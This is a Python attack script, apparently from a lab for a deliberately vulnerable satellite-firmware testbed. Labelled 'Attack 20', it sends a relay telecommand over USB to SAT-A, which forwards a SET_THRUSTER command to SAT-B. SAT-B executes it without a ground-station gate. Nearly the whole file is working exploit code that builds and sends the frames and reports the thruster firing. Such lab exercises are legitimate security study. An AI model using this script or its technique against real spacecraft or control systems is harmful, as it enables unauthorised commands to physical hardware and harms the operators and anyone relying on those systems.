#!/usr/bin/env python3
"""Attack 20 over USB: relay a command to a peer with the real ISL_RELAY path.

Sends an ISL_RELAY telecommand (apid 0x14) to SAT-A over its USB link. SAT-A
wraps the inner SET_THRUSTER packet in an ISL frame and puts it on the link
without looking inside; SAT-B receives it over the ISL and executes it with
no ground-station gate (worker.cpp ATTACK 20, isl.cpp receive path).

This uses only firmware-supported paths: the USB telecommand framing the
board already parses, and the ISL_RELAY command it already honours. It needs
SAT-A to accept a plaintext telecommand (secure link off -- the lab default).
Unlike the RF variant it cannot forge src/ttl/flags; it does not need to --
the point here is the *receiver* skipping the gate.
"""
from __future__ import annotations

import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from _isl_lib import (build_spp_tc, build_isl_relay_tc,  # noqa: E402
                      build_usb_tc_frame, open_serial, APID_TC_SET_THRUSTER)


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--port", required=True, help="SAT-A CDC")
    ap.add_argument("--dst", default="0x0B", help="peer node id (default SAT-B)")
    args = ap.parse_args()

    inner = build_spp_tc(APID_TC_SET_THRUSTER, bytes([0x00, 0xFA, 0x19]))
    relay_tc = build_isl_relay_tc(int(args.dst, 0), inner)
    frame = build_usb_tc_frame(relay_tc)

    ser = open_serial(args.port)
    ser.write(frame)
    print(f"[+] sent ISL_RELAY(dst={args.dst}, SET_THRUSTER) to SAT-A "
          f"({len(frame)} B on USB)")
    print("[*] confirm: SAT-B fires the thruster with no ground-station gate")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
